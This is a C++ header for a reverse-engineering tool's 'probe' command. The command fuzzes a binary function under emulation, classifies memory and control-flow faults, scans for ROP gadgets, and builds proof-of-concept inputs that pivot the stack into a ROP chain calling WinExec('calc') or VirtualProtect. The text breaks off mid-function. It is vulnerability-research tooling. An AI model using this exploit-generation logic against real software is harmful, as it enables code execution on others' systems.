#pragma once
// SweepVerb.h -- `probe` (aliases `sweep`, `explore`): automatic input exploration and fault discovery
// for one function. Builds many candidate inputs, runs each against the function's own machine code under
// Unicorn in dc's seeded world with strict memory (so an access past a caller buffer faults), retains the
// inputs that reach new code, and reports the ones that misbehave: out-of-range reads/writes, null and
// small-pointer dereferences, non-canonical pointers, wild control flow, hangs. Each distinct defect
// becomes a small, replayable case. See docs/PROBE.md.
//
// Included INTO Cli.cpp after EmulateVerb.h (uses ResolveModuleName, FindModulePath, ResolveFnArg,
// rmnames, JsonEsc, rmstore, annot::Sha256File, WideToUtf8/WidenUtf8, emuverb::ParseU64/RegIndex).
//
//   reverseme probe <module> <fn> [options]
//   reverseme probe replay <module> <case.json>
//   reverseme probe list   <module> [<fn>]

#include "dc/Sweep.h"
#include "dc/Bridge.h"

namespace probeverb {

inline int Usage() {
    std::cerr <<
        "usage: reverseme probe <module> <fn> [--args rcx=TYPE,rdx=TYPE,r8=TYPE,r9=TYPE]\n"
        "                       [--reg NAME=V]... [--mem VA=HEX]... [--seed N] [--cases N]\n"
        "                       [--max-steps N] [--max-ms N] [--shrink-rounds N] [--max-corpus N]\n"
        "                       [--follow[ N]] [--no-follow] [--chase[ N]] [--no-chase]\n"
        "                       [--corpus DIR]... [--resume] [--batch [--filter S] [--min-size N] [--max-size N] [--rank R]]\n"
        "                       [--out DIR] [--no-strict-memory] [--dry-run] [--json]\n"
        "       reverseme probe replay <module> <case.json>\n"
        "       reverseme probe list <module> [<fn>]\n"
        "       reverseme probe gadgets <module> [--kind K] [--limit N]\n"
        "       reverseme probe poc <module> <case.json> [--call NAME] [--arg TEXT] [--out FILE] [--json] [--no-verify]\n"
        "       reverseme probe --selftest\n"
        "  TYPE: int | u32 | buf:N | str:N | ptr | same:rcx | len:rcx | <number> (a fixed register)\n";
    return rmhelp::UsageHint("probe");
}

inline int RegToArg(const std::string& n) {   // rcx/rdx/r8/r9 -> 0..3 (the positional argument index); -1 otherwise
    std::string s; for (char c : n) s += (char)tolower((unsigned char)c);
    if (s == "rcx") return 0; if (s == "rdx") return 1; if (s == "r8") return 2; if (s == "r9") return 3; return -1;
}

// Parse one `reg=TYPE` entry into the argument model. Returns false (with a message in `err`) on a bad type.
inline bool ParseArgType(int slot, const std::string& t, probe::ArgSpec args[4],
                         std::vector<std::pair<int, uint64_t>>& fixedReg, std::string& err) {
    static const int gpr[4] = { 1, 2, 8, 9 };
    auto numN = [&](const std::string& s, uint32_t& n) { char* e = nullptr; unsigned long v = strtoul(s.c_str(), &e, 0); n = (uint32_t)v; return e && !*e && v > 0; };
    if (t == "int") { args[slot] = { probe::Kind::Int, 0, -1, true }; return true; }
    if (t == "u32") { args[slot] = { probe::Kind::U32, 0, -1, true }; return true; }
    if (t == "ptr") { args[slot] = { probe::Kind::Ptr, 0, -1, true }; return true; }
    if (t.rfind("buf:", 0) == 0) { uint32_t n; if (!numN(t.substr(4), n)) { err = "bad buffer length in " + t; return false; } args[slot] = { probe::Kind::Buf, n, -1, true }; return true; }
    if (t.rfind("str:", 0) == 0) { uint32_t n; if (!numN(t.substr(4), n)) { err = "bad string length in " + t; return false; } args[slot] = { probe::Kind::Str, n, -1, true }; return true; }
    if (t.rfind("same:", 0) == 0) { int r = RegToArg(t.substr(5)); if (r < 0) { err = "same: needs a register (rcx/rdx/r8/r9) in " + t; return false; } args[slot] = { probe::Kind::Same, 0, r, true }; return true; }
    if (t.rfind("len:", 0) == 0) { int r = RegToArg(t.substr(4)); if (r < 0) { err = "len: needs a register (rcx/rdx/r8/r9) in " + t; return false; } args[slot] = { probe::Kind::Len, 0, r, true }; return true; }
    // a bare number: a fixed register value, not a probed slot
    uint64_t v; if (emuverb::ParseU64(t, v)) { fixedReg.push_back({ gpr[slot], v }); args[slot].present = false; return true; }
    err = "unknown argument type " + t;
    return false;
}

// Default argument model from dc's inferred parameter shapes (section 3).
inline void DefaultArgs(const std::string& pe, uint32_t rva, probe::ArgSpec args[4]) {
    std::vector<dcbridge::ParamShape> shapes;
    if (dcbridge::ParamShapes(pe, rva, shapes) && !shapes.empty()) {
        int n = (int)std::min<size_t>(shapes.size(), 4);
        for (int i = 0; i < n; ++i) {
            if (shapes[i].ptr) args[i] = { probe::Kind::Buf, 256, -1, true };
            else if (shapes[i].isFloat) args[i] = { probe::Kind::U32, 0, -1, true };
            else args[i] = { probe::Kind::Int, 0, -1, true };
        }
        // a buffer followed by an integer slot is the common (buffer, length, ...) shape
        for (int i = 1; i < n; ++i)
            if (args[i].kind == probe::Kind::Int && args[i - 1].kind == probe::Kind::Buf) args[i] = { probe::Kind::Len, 0, i - 1, true };
        return;
    }
    // no summary: the common (buffer, length, ...) fallback
    args[0] = { probe::Kind::Buf, 64, -1, true };
    args[1] = { probe::Kind::Len, 0, 0, true };
    args[2] = { probe::Kind::Int, 0, -1, true };
    args[3] = { probe::Kind::Int, 0, -1, true };
}

inline std::string ArgsLabel(const probe::ArgSpec args[4], const std::vector<std::pair<int, uint64_t>>& fixedReg) {
    const char* rn[4] = { "rcx", "rdx", "r8", "r9" };
    const int gpr[4] = { 1, 2, 8, 9 };
    std::string s;
    for (int i = 0; i < 4; ++i) {
        std::string t;
        if (args[i].present) {
            switch (args[i].kind) {
                case probe::Kind::Int: t = "int"; break;
                case probe::Kind::U32: t = "u32"; break;
                case probe::Kind::Ptr: t = "ptr"; break;
                case probe::Kind::Buf: t = "buf:" + std::to_string(args[i].len); break;
                case probe::Kind::Str: t = "str:" + std::to_string(args[i].len); break;
                case probe::Kind::Same: t = "same:" + std::string(rn[args[i].ref]); break;
                case probe::Kind::Len: t = "len:" + std::string(rn[args[i].ref]); break;
            }
        } else {
            for (auto& [idx, v] : fixedReg) if (idx == gpr[i]) { char b[20]; snprintf(b, sizeof b, "0x%llX", (unsigned long long)v); t = b; }
        }
        if (!t.empty()) { if (!s.empty()) s += " "; s += std::string(rn[i]) + "=" + t; }
    }
    return s.empty() ? "(none)" : s;
}

// Build a name-lookup closure for the faulting instruction report.
inline std::function<std::string(uint64_t)> NameAt(const std::string& moduleName, const std::string& pe, uint64_t base) {
    const rmnames::Provider& P = rmnames::For(moduleName, pe, base);
    return [&P, base, pe](uint64_t va) -> std::string {
        char b[64];
        if (va >= base && va - base < 0x80000000ull) {
            uint32_t r = (uint32_t)(va - base);
            // the function containing this address in the shared function model (`funcs`, the GUI): .pdata with chunks
            // and split-off continuations folded into their owner, so a fragment reads as Owner+0x4B, not sub_<fragment>
            unsigned own = r, end = 0; std::string ferr;
            if (!NativeAnalyze::FindContainingFunction(pe, r, own, end, ferr) || own > r) own = r;
            std::string fn;
            if (auto e = P.find(own)) fn = rmnames::Shown(*e);
            else { snprintf(b, sizeof b, "sub_%llX", (unsigned long long)(base + own)); fn = b; }
            if (own == r) return fn;
            snprintf(b, sizeof b, "+0x%X", r - own);
            return fn + b;
        }
        snprintf(b, sizeof b, "0x%llX", (unsigned long long)va); return b;
    };
}

// Build the strict-memory EmuIn for one case (shared by the session runner and replay).
inline dcbridge::EmuIn BuildEmuIn(const probe::ProbeOptions& opt, const probe::Input& in,
                                  const std::vector<std::pair<int, uint64_t>>& fixedReg,
                                  const std::vector<std::pair<uint64_t, std::vector<uint8_t>>>& fixedMem) {
    probe::Placement pl = probe::Place(in, opt.args);
    dcbridge::EmuIn ein;
    ein.seed = in.seed; ein.maxSteps = opt.maxSteps;
    ein.strictMem = opt.strictMem; ein.strictRanges = pl.ranges;
    ein.followCalls = opt.followCalls; ein.followIndirect = opt.followIndirect; ein.followDepth = opt.followDepth;
    ein.regs = pl.regs;
    for (auto& r : fixedReg) ein.regs.push_back(r);
    ein.mem = pl.mem;
    for (auto& m : fixedMem) ein.mem.push_back(m);
    return ein;
}
inline void FillOutcome(probe::Outcome& oc, const probe::ProbeOptions& opt, const probe::Input& in, const dcbridge::EmuOut& out) {
    oc.faultAddr = out.faultAddr; oc.ip = out.faultIp; oc.steps = out.steps; oc.nullPage = out.nullPage; oc.pcs = out.pcs;
    oc.size = out.faultSize; oc.write = out.faultWrite; oc.insn = out.faultInsn; oc.baseReg = out.faultBaseReg;
    oc.base = out.faultBase; oc.chain = out.faultChain; oc.chainTo = out.faultChainTo; oc.why = out.why;
    oc.valueKnown = out.faultValueKnown; oc.value = out.faultValue; oc.valueReg = out.faultValueReg;
    oc.copy = out.faultCopy; oc.copyName = out.faultCopyName;
    oc.copyDst = out.copyDst; oc.copySrc = out.copySrc; oc.copyLen = out.copyLen;
    oc.returnSlot = out.faultReturnSlot; oc.cookieSlot = out.faultCookieSlot; oc.cookieProtected = out.cookieProtected;
    oc.calls.clear();
    for (auto& c : out.calls) {
        probe::CallFact cf; cf.ip = c.ip; cf.target = c.target; cf.base = c.base; cf.slotOff = c.slotOff;
        cf.tail = c.tail; cf.imp = c.imp; cf.baseReg = c.baseReg;
        for (int k = 0; k < 4 && k < (int)c.a.size(); ++k) cf.a[k] = c.a[k];
        oc.calls.push_back(std::move(cf));
    }
    probe::Classify(oc, opt, in, out.writes, out.why, (uint64_t)out.endKind);
}

// Wire opt.runOne to a one-shot Emulate (used by replay, which runs a single case).
inline void WireRunOne(probe::ProbeOptions& opt, const std::string& pe,
                       const std::vector<std::pair<int, uint64_t>>& fixedReg,
                       const std::vector<std::pair<uint64_t, std::vector<uint8_t>>>& fixedMem) {
    opt.runOne = [&opt, pe, fixedReg, fixedMem](const probe::Input& in, probe::Outcome& oc, std::string& err) -> bool {
        dcbridge::EmuIn ein = BuildEmuIn(opt, in, fixedReg, fixedMem);
        dcbridge::EmuOut out;
        if (!dcbridge::Emulate(pe, opt.rva, ein, out, err)) return false;
        FillOutcome(oc, opt, in, out);
        return true;
    };
}

inline std::string DefaultOut(const std::string& pe, uint32_t rva) {
    std::string sha = annot::Sha256File(pe); if (sha.size() > 16) sha = sha.substr(0, 16);
    char rv[16]; snprintf(rv, sizeof rv, "0x%x", rva);
    return rmstore::SubDir("probe") + "/" + sha + "/" + rv;
}

// ---- the text / JSON report -------------------------------------------------
// "Fn+0x71 calls Callee  >  Callee+0x12 calls Helper  >  continues into sub_X" -- the followed calls down to the fault.
inline std::string ChainText(const probe::ProbeOptions& opt, const probe::Finding& f, const std::string& faultAt) {
    auto N = [&](uint64_t v) { return opt.nameAt ? opt.nameAt(v) : std::to_string(v); };
    std::string s, lastTo;
    for (size_t k = 0; k < f.chain.size(); ++k) {
        if (k) s += "  >  ";
        lastTo = k < f.chainTo.size() ? N(f.chainTo[k]) : "";
        s += N(f.chain[k]) + " calls " + (lastTo.empty() ? "?" : lastTo);
    }
    // the fault is not inside the last callee's own function: it jumped / fell through into other code
    std::string faultFn = faultAt.substr(0, faultAt.find('+'));
    if (!lastTo.empty() && faultFn != lastTo) s += "  >  continues into " + faultAt;
    return s;
}

inline void PrintReport(const probe::ProbeOptions& opt, const probe::ProbeResult& res) {
    printf("probe %s %s  %s\n", opt.module.c_str(), opt.fnName.c_str(), ArgsLabel(opt.args, {}).c_str());
    printf("%d cases, %d retained, %d new instructions, %zu distinct fault(s)%s\n",
           res.cases, res.retained, res.newInsns, res.findings.size(),
           res.unsupported ? ("; " + std::to_string(res.unsupported) + " unsupported").c_str() : "");
    if (res.findings.empty()) { printf("\nno faults found\n"); return; }
    int idx = 1;
    for (auto& f : res.findings) {
        std::string at = opt.nameAt ? opt.nameAt(f.ip) : "-";
        printf("\n#%d  %s  at %s  (%d hit%s)\n", idx, f.kind.c_str(), at.c_str(), f.hits, f.hits == 1 ? "" : "s");
        printf("    what   %s\n", f.explain.c_str());
        printf("    facts  primitive=%s rank=%d", f.primitive.c_str(), f.rank);
        if (f.controlledDst) printf(" dst=input");
        if (f.controlledSrc) printf(" src=input");
        if (f.controlledLen) printf(" len=input");
        if (f.controlledValue) printf(" value=input");
        if (f.controlledTarget) printf(" target=input");
        if (f.cookieSlot) printf(" cookie=covered");
        else if (f.kind == "stack.smash") printf(" cookie%s", f.cookieProtected ? "=checked" : "=absent");
        if (f.write && f.controlledDst && f.controlledValue) printf(" write-what-where");
        if (f.controlledTarget && (f.kind == "exec" || f.kind == "pointer" || f.kind == "stack.smash" || f.kind == "call" || f.kind == "vtable")) printf(" control-flow");
        if (f.seedDependent) printf(" seed-dependent");
        if (f.cookieBypass) printf(" cookie-bypass");
        printf("\n");
        if (!f.insn.empty()) printf("    insn   0x%llX  %s\n", (unsigned long long)f.ip, f.insn.c_str());
        if (!f.chain.empty()) {
            printf("    path   %s\n", ChainText(opt, f, at).c_str());
        }
        for (int k = 0; k < idx - 1; ++k)
            if (res.findings[k].ip == f.ip) { printf("    note   same instruction as #%d, reached with a different bad value\n", k + 1); break; }
        printf("    case   %s\n", f.repro.c_str());
        ++idx;
    }
}

// Analyse opt.rva once, run every generated case against it, fill `res`. Shared by the single-function
// path and batch mode. Returns false (with err) if the function can't be analysed or Unicorn is missing.
inline bool RunProbeOn(probe::ProbeOptions& opt,
                       const std::vector<std::pair<int, uint64_t>>& fixedReg,
                       const std::vector<std::pair<uint64_t, std::vector<uint8_t>>>& fixedMem,
                       probe::ProbeResult& res, std::string& err) {
    std::string serr;
    bool started = dcbridge::EmulateSession(opt.pePath, opt.rva,
        [&](const std::function<bool(const dcbridge::EmuIn&, dcbridge::EmuOut&)>& sessRun) {
            opt.runOne = [&](const probe::Input& in, probe::Outcome& oc, std::string& e) -> bool {
                dcbridge::EmuIn ein = BuildEmuIn(opt, in, fixedReg, fixedMem);
                dcbridge::EmuOut out;
                if (!sessRun(ein, out)) { e = "emulation failed"; return false; }
                FillOutcome(oc, opt, in, out);
                return true;
            };
            res = probe::Run(opt);
        }, serr);
    if (!started) { err = serr; return false; }
    if (!res.err.empty()) { err = res.err; return false; }
    return true;
}

// reverseme probe replay <module> <case.json>: reconstruct the stored case, run it once, require the
// stored signature. Exit 0 reproduced, 4 signature differs, 1 usage, 2/3 resolution/emulation error.
inline int Replay(int argc, char** argv) {
    if (argc < 5) { std::cerr << "usage: reverseme probe replay <module> <case.json>\n"; return 1; }
    std::string moduleName = ResolveModuleName(argv[3]);
    std::string casePath = argv[4];
    std::ifstream cf(casePath);
    if (!cf) { std::cerr << "[ERROR] can't read case file " << casePath << "\n"; return 2; }
    std::string js((std::istreambuf_iterator<char>(cf)), std::istreambuf_iterator<char>());
    rmjson::Value cv; std::string perr;
    if (!rmjson::Parse(js, cv, perr)) { std::cerr << "[ERROR] bad case JSON: " << perr << "\n"; return 2; }
    uint32_t rva = (uint32_t)strtoul(cv["rva"].str("0").c_str(), nullptr, 0);
    std::string storedSig = cv["signature"].str();
    probe::Input in; probe::ArgSpec args[4]; std::string sig2, err;
    if (!probe::ParseCase(js, in, args, sig2, err)) { std::cerr << "[ERROR] parse case: " << err << "\n"; return 2; }

    std::string path; uint64_t base = 0;
    if (!FindModulePath(moduleName, path, base)) { std::cerr << "[ERROR] couldn't find " << moduleName << " on disk.\n"; return 2; }
    std::string pe = WideToUtf8(path);

    probe::ProbeOptions opt;
    opt.module = moduleName; opt.pePath = pe; opt.base = base; opt.rva = rva;
    for (int i = 0; i < 4; ++i) opt.args[i] = args[i];
    opt.nameAt = NameAt(moduleName, pe, base);

    // honor the run configuration the case was found under (P0.1); old files without it keep the defaults
    probe::CaseConfig cfg;
    std::vector<std::pair<int, uint64_t>> fixedReg; std::vector<std::pair<uint64_t, std::vector<uint8_t>>> fixedMem;
    if (probe::ParseCaseConfig(js, cfg) && cfg.present) {
        opt.maxSteps = cfg.maxSteps; opt.strictMem = cfg.strictMem;
        opt.followCalls = cfg.followCalls; opt.followDepth = cfg.followDepth;
        opt.chase = cfg.chase; opt.chaseDepth = cfg.chaseDepth;
        fixedReg = cfg.fixedReg; fixedMem = cfg.fixedMem;
        if (!cfg.moduleSha.empty()) {
            std::string sha = annot::Sha256File(pe); if (sha.size() > 16) sha = sha.substr(0, 16);
            if (sha != cfg.moduleSha) fprintf(stderr, "[ReverseMe] probe replay: module hash differs (case %s, file %s); replaying anyway\n", cfg.moduleSha.c_str(), sha.c_str());
        }
    } else {
        opt.maxSteps = 200000;
    }
    WireRunOne(opt, pe, fixedReg, fixedMem);

    probe::Outcome oc;
    if (!opt.runOne(in, oc, err)) { std::cerr << "[ERROR] probe replay: " << err << "\n"; return 3; }
    std::string at = opt.nameAt(oc.ip);
    printf("replay %s %s  seed %llu\n", moduleName.c_str(), opt.nameAt(base + rva).c_str(), (unsigned long long)in.seed);
    printf("got:    %s  at %s  fault 0x%llX  region %s  steps %llu\n",
           oc.kind.empty() ? "(clean return)" : oc.kind.c_str(), at.c_str(),
           (unsigned long long)oc.faultAddr, oc.region.c_str(), (unsigned long long)oc.steps);
    if (oc.signature == storedSig) { printf("match:  %s\n", storedSig.c_str()); return 0; }
    printf("DIFFERS\n  stored: %s\n  got:    %s\n", storedSig.c_str(), oc.signature.empty() ? "(no fault)" : oc.signature.c_str());
    return 4;
}

// reverseme probe gadgets <module> [--kind K] [--limit N]: executable-section gadgets the PoC builder can use.
inline int Gadgets(int argc, char** argv) {
    if (argc < 4) { std::cerr << "usage: reverseme probe gadgets <module> [--kind K] [--limit N]\n"; return 1; }
    std::string moduleName = ResolveModuleName(argv[3]);
    std::string path; uint64_t base = 0;
    if (!FindModulePath(moduleName, path, base)) { std::cerr << "[ERROR] couldn't find " << moduleName << " on disk.\n"; return 2; }
    std::string kind, err; int limit = 40;
    for (int i = 4; i < argc; ++i) {
        std::string a = argv[i];
        if (a == "--kind" && i + 1 < argc) kind = argv[++i];
        else if (a == "--limit" && i + 1 < argc) limit = atoi(argv[++i]);
        else { std::cerr << "[ERROR] probe gadgets: unknown option " << a << "\n"; return 1; }
    }
    std::vector<dcbridge::Gadget> gs;
    if (!dcbridge::ScanGadgets(WideToUtf8(path), gs, err)) { std::cerr << "[ERROR] " << err << "\n"; return 3; }
    auto H = [](uint64_t v) { char b[20]; snprintf(b, sizeof b, "0x%llX", (unsigned long long)v); return std::string(b); };
    int shown = 0;
    for (auto& g : gs) {
        if (!kind.empty() && g.kind != kind) continue;
        if (shown++ >= limit) break;
        printf("%-10s  %-14s  %s%s\n", g.kind.c_str(), H(g.va).c_str(), g.text.c_str(), g.imp.empty() ? "" : ("  -> " + g.imp).c_str());
    }
    printf("%zu gadget(s) scanned, %d shown\n", gs.size(), shown);
    return 0;
}

// reverseme probe poc <module> <case.json> [--call NAME] [--arg TEXT] [--out FILE] [--json] [--no-verify]
// Build a concrete control-flow input: patch the field that controls rip, place a short ROP chain in a
// controlled buffer, and optionally verify the final import call in the emulator.
inline int Poc(int argc, char** argv) {
    if (argc < 5) { std::cerr << "usage: reverseme probe poc <module> <case.json> [--call NAME] [--arg TEXT] [--out FILE] [--json] [--no-verify]\n"; return 1; }
    std::string moduleName = ResolveModuleName(argv[3]);
    std::string casePath = argv[4], callName = "WinExec", argText = "calc", outPath;
    bool json = false, verify = true, onlyBypass = false;
    for (int i = 5; i < argc; ++i) {
        std::string a = argv[i];
        auto next = [&]() { return i + 1 < argc ? std::string(argv[++i]) : std::string(); };
        if (a == "--call") callName = next();
        else if (a == "--arg") argText = next();
        else if (a == "--out") outPath = next();
        else if (a == "--json") json = true;
        else if (a == "--verify") verify = true;
        else if (a == "--no-verify") verify = false;
        else if (a == "--cookie-bypass") onlyBypass = true;
        else { std::cerr << "[ERROR] probe poc: unknown option " << a << "\n"; return 1; }
    }
    std::ifstream cf(casePath); if (!cf) { std::cerr << "[ERROR] can't read case " << casePath << "\n"; return 2; }
    std::string js((std::istreambuf_iterator<char>(cf)), std::istreambuf_iterator<char>());
    rmjson::Value cv; std::string perr;
    if (!rmjson::Parse(js, cv, perr)) { std::cerr << "[ERROR] bad case JSON: " << perr << "\n"; return 2; }
    if (onlyBypass && !cv["cookie_bypass"].boolean(false)) { std::cerr << "[ERROR] probe poc: --cookie-bypass but the case is not a cookie-bypassing control-flow primitive\n"; return 4; }
    uint32_t rva = (uint32_t)strtoul(cv["rva"].str("0").c_str(), nullptr, 0);
    probe::Input in; probe::ArgSpec args[4]; std::string sig, err;
    if (!probe::ParseCase(js, in, args, sig, err)) { std::cerr << "[ERROR] parse case: " << err << "\n"; return 2; }
    std::string path; uint64_t base = 0;
    if (!FindModulePath(moduleName, path, base)) { std::cerr << "[ERROR] couldn't find " << moduleName << " on disk.\n"; return 2; }
    std::string pe = WideToUtf8(path);

    probe::ProbeOptions opt; probe::CaseConfig cfg;
    opt.module = moduleName; opt.pePath = pe; opt.base = base; opt.rva = rva;
    for (int i = 0; i < 4; ++i) opt.args[i] = args[i];
    opt.nameAt = NameAt(moduleName, pe, base); opt.fnName = opt.nameAt(base + rva);
    if (probe::ParseCaseConfig(js, cfg) && cfg.present) {
        opt.maxSteps = cfg.maxSteps; opt.strictMem = cfg.strictMem; opt.followCalls = cfg.followCalls;
        opt.followDepth = cfg.followDepth; opt.chase = cfg.chase; opt.chaseDepth = cfg.chaseDepth;
        opt.fixedReg = cfg.fixedReg; opt.fixedMem = cfg.fixedMem;
    }
    opt.followIndirect = true;   // a PoC call target is a pivot/gadget in the image; execute it
    // the case's own outcome/facts
    probe::Outcome oc;
    if (!opt.runOne) WireRunOne(opt, pe, opt.fixedReg, opt.fixedMem);
    if (!opt.runOne(in, oc, err)) { std::cerr << "[ERROR] probe poc: " << err << "\n"; return 3; }

    std::vector<dcbridge::Gadget> gadgets;
    if (!dcbridge::ScanGadgets(pe, gadgets, err)) { std::cerr << "[ERROR] " << err << "\n"; return 3; }
    auto lower = [](std::string s) { for (char& c : s) c = (char)tolower((unsigned char)c); return s; };
    auto findG = [&](const std::string& kind, int reg) -> const dcbridge::Gadget* {
        for (auto& g : gadgets) if (g.kind == kind && (reg < 0 || g.reg == reg)) return &g;
        return nullptr;
    };
    auto findIat = [&](const std::string& name) -> const dcbridge::Gadget* {
        std::string w = lower(name);
        for (auto& g : gadgets) if ((g.kind == "jmp_iat" || g.kind == "call_iat") && lower(g.imp) == w) return &g;
        return nullptr;
    };
    auto H = [](uint64_t v) { char b[20]; snprintf(b, sizeof b, "0x%llX", (unsigned long long)v); return std::string(b); };
    auto isCall = [](const std::string& s) { return s.rfind("call", 0) == 0 || s.rfind("jmp", 0) == 0; };
    auto slotDisp = [](const std::string& s) -> int64_t {
        size_t p = s.find('+'); if (p == std::string::npos) return 0;
        size_t q = p + 1; while (q < s.size() && (s[q] == ' ' || s[q] == '0' || s[q] == 'x')) ++q;
        return (int64_t)strtoull(s.c_str() + q, nullptr, 16);
    };
    // a buffer the chain can live in
    struct Buf { int parent = -1; uint64_t va = 0; std::vector<uint8_t>* bytes = nullptr; uint32_t cap = 0; };
    auto bufOf = [&](int parent) -> Buf {
        Buf b; b.parent = parent;
        if (parent >= 0 && parent < 4 && args[parent].present && (args[parent].kind == probe::Kind::Buf || args[parent].kind == probe::Kind::Str)) {
            b.cap = probe::EffLen(in, args, parent); b.va = probe::BufferVA(parent, b.cap, in.highPlace); b.bytes = &in.arg[parent].bytes;
        } else if (parent >= 4 && parent - 4 < (int)in.chase.size()) {
            int c = parent - 4; b.cap = in.chase[c].len; b.va = probe::ChaseRunStart(c); b.bytes = &in.chase[c].bytes;
        }
        return b;
    };
    auto ensure = [&](Buf& b, uint32_t need) -> bool {
        if (!b.bytes) return false;
        if (b.parent >= 0 && b.parent < 4) {
            if (args[b.parent].len < need) args[b.parent].len = need;
            if (in.argLen[b.parent] == 0xFFFFFFFFu || in.argLen[b.parent] < need) in.argLen[b.parent] = need;
            b.cap = probe::EffLen(in, args, b.parent);
            b.va = probe::BufferVA(b.parent, b.cap, in.highPlace);
        } else if (b.parent >= 4) {
            int c = b.parent - 4; if (in.chase[c].len < need) in.chase[c].len = need; b.cap = in.chase[c].len; b.va = probe::ChaseRunStart(c);
        }
        if (b.bytes->size() < need) b.bytes->resize(need, 0);
        return true;
    };
    auto write64 = [](std::vector<uint8_t>& b, size_t off, uint64_t v) {
        if (b.size() < off + 8) b.resize(off + 8, 0);
        for (int k = 0; k < 8; ++k) b[off + k] = (uint8_t)(v >> (8 * k));
    };
    auto fieldOf = [&](uint64_t value, probe::FieldLoc& fl) { return probe::LocateField(value, in, args, fl); };
    auto regForParent = [](int parent) { return parent == 0 ? 1 : parent == 1 ? 2 : parent == 2 ? 8 : parent == 3 ? 9 : -1; };

    // a call whose target (or the vtable pointer it reads) is input-derived is a control-flow
    // primitive even though the emulator stubs the call instead of faulting.
    const probe::CallFact* ctl = nullptr; probe::FieldLoc cfl {}; bool ctlVtable = false;
    for (auto& c : oc.calls) {
        if (!c.imp.empty() || !c.target || c.tail) continue;
        probe::FieldLoc ft {}, fb {};
        bool ht = probe::LocateField(c.target, in, args, ft);
        bool hb = c.base && probe::LocateField(c.base, in, args, fb);
        if (ht || hb) { ctl = &c; cfl = ht ? ft : fb; ctlVtable = !ht; break; }
    }
    std::string caseKind = cv["kind"].str();
    int caseFp = (int)cv["field"]["parent"].num(-1);
    uint32_t caseFo = (uint32_t)cv["field"]["off"].num(0), caseFw = (uint32_t)cv["field"]["width"].num(0);
    uint64_t caseTarget = strtoull(cv["fault_addr"].str("0").c_str(), nullptr, 0);
    int64_t caseSlot = (int64_t)cv["slot_off"].num(0);
    std::string control = "None";
    if (oc.returnSlot || oc.kind == "stack.smash") control = "Return";
    else if (caseKind == "call" || caseKind == "vtable") control = caseKind == "vtable" ? "VTable" : "FunctionPointer";
    else if (ctl) control = ctlVtable ? "VTable" : "FunctionPointer";
    else if (oc.kind == "call" || oc.kind == "vtable") control = oc.kind == "vtable" ? "VTable" : "FunctionPointer";
    else if (isCall(oc.insn) && (oc.kind == "exec" || oc.kind == "pointer")) control = "FunctionPointer";
    else if (isCall(oc.insn)) control = "Call";
    if (control == "FunctionPointer" && oc.insn.find('[') != std::string::npos) control = "VTable";
    if (control == "None" || control == "Call") {
        std::cerr << "[ERROR] probe poc: the case is not a controlled call/jump/return (kind=" << oc.kind << ", insn=" << oc.insn << ")\n";
        return 4;
    }

    // choose the chain buffer and the field that becomes rip
    int fieldParent = -1, chainParent = -1; uint32_t fieldOff = 0, fieldWidth = 0;
    uint64_t fieldBase = 0, chainVA = 0, targetValue = oc.valueKnown ? oc.value : oc.faultAddr;
    probe::FieldLoc fl;
    if (caseKind == "call" || caseKind == "vtable") {
        targetValue = caseTarget; fieldParent = caseFp; fieldOff = caseFo; fieldWidth = caseFw; chainParent = caseFp;
    } else if (ctl) {
        targetValue = ctlVtable ? ctl->base : ctl->target;
        fieldParent = cfl.parent; fieldOff = cfl.off; fieldWidth = cfl.width; chainParent = cfl.parent;
    }
    if (control == "Return") {
        if (oc.copy) {
            // the return value is copied from a source buffer
            targetValue = oc.copySrc;
            for (int p = 0; p < 4; ++p) {
                if (!args[p].present || (args[p].kind != probe::Kind::Buf && args[p].kind != probe::Kind::Str)) continue;
                uint64_t bv = probe::BufferVA(p, probe::EffLen(in, args, p), in.highPlace);
                if (oc.copySrc >= bv && oc.copySrc < bv + probe::EffLen(in, args, p)) { chainParent = p; fieldBase = bv; break; }
            }
            if (chainParent < 0) for (size_t c = 0; c < in.chase.size(); ++c) {
                uint64_t bv = probe::ChaseRunStart((int)c);
                if (oc.copySrc >= bv && oc.copySrc < bv + in.chase[c].len) { chainParent = 4 + (int)c; fieldBase = bv; break; }
            }
        } else if (fieldOf(targetValue, fl)) {
            fieldParent = fl.parent; fieldOff = fl.off; fieldWidth = fl.width; chainParent = fl.parent;
            Buf b = bufOf(fl.parent); fieldBase = b.va;
        }
    } else {
        if (fieldOf(targetValue, fl)) { fieldParent = fl.parent; fieldOff = fl.off; fieldWidth = fl.width; chainParent = fl.parent; }
        else if (oc.base && fieldOf(oc.base, fl)) { fieldParent = fl.parent; fieldOff = fl.off; fieldWidth = fl.width; chainParent = fl.parent; }
        Buf b = bufOf(chainParent); fieldBase = b.va;
    }
    if (chainParent < 0) {
        // fall back to the first buffer argument
        for (int p = 0; p < 4; ++p) if (args[p].present && (args[p].kind == probe::Kind::Buf || args[p].kind == probe::Kind::Str)) { chainParent = p; break; }
    }
    Buf cb = bufOf(chainParent);
    if (!cb.bytes) { std::cerr << "[ERROR] probe poc: no input buffer to hold a chain\n"; return 4; }

    // gadgets for the requested import
    const dcbridge::Gadget* callG = findIat(callName);
    if (!callG && callName == "WinExec") { callName = "VirtualProtect"; callG = findIat(callName); }
    if (!callG && callName == "VirtualProtect") { callName = "ExitProcess"; callG = findIat(callName); }
    const dcbridge::Gadget* popRcx = findG("pop", 1), *popRdx = findG("pop", 2), *popR8 = findG("pop", 8), *popR9 = findG("pop", 9);
    const dcbridge::Gadget* pivot = nullptr;
    auto regOfName = [](std::string s) -> int {
        static const char* n[16] = { "rax","rcx","rdx","rbx","rsp","rbp","rsi","rdi","r8","r9","r10","r11","r12","r13","r14","r15" };
        for (int i = 0; i < 16; ++i) if (s == n[i]) return i;
        return -1;
    };
    std::string caseBaseReg = cv["base_reg"].str();
    int pivotReg = control == "VTable"
        ? regOfName(caseBaseReg.empty() ? (ctl ? ctl->baseReg : std::string()) : caseBaseReg)
        : regForParent(chainParent < 4 ? chainParent : fieldParent);
    if (control == "VTable" && pivotReg < 0) pivotReg = regForParent(fieldParent);
    if (control != "Return" && chainParent >= 4) { int r = regOfName(caseBaseReg); if (r >= 0) pivotReg = r; }
    if (control == "Return") pivot = findG("pivot", 4);   // pop rsp; ret (the next qword is the chain VA)
    else { if (pivotReg >= 0) pivot = findG("pivot", pivotReg); if (!pivot) pivot = findG("pivot", 4); }
    // place the chain and the argument string. A return pivot (pop rsp) needs the chain VA on the
    // overwritten stack; a register pivot (xchg rsp, reg) starts at the buffer base.
    uint32_t chainOff = control == "Return" ? 0x80 : 0x00, need = 0x200;
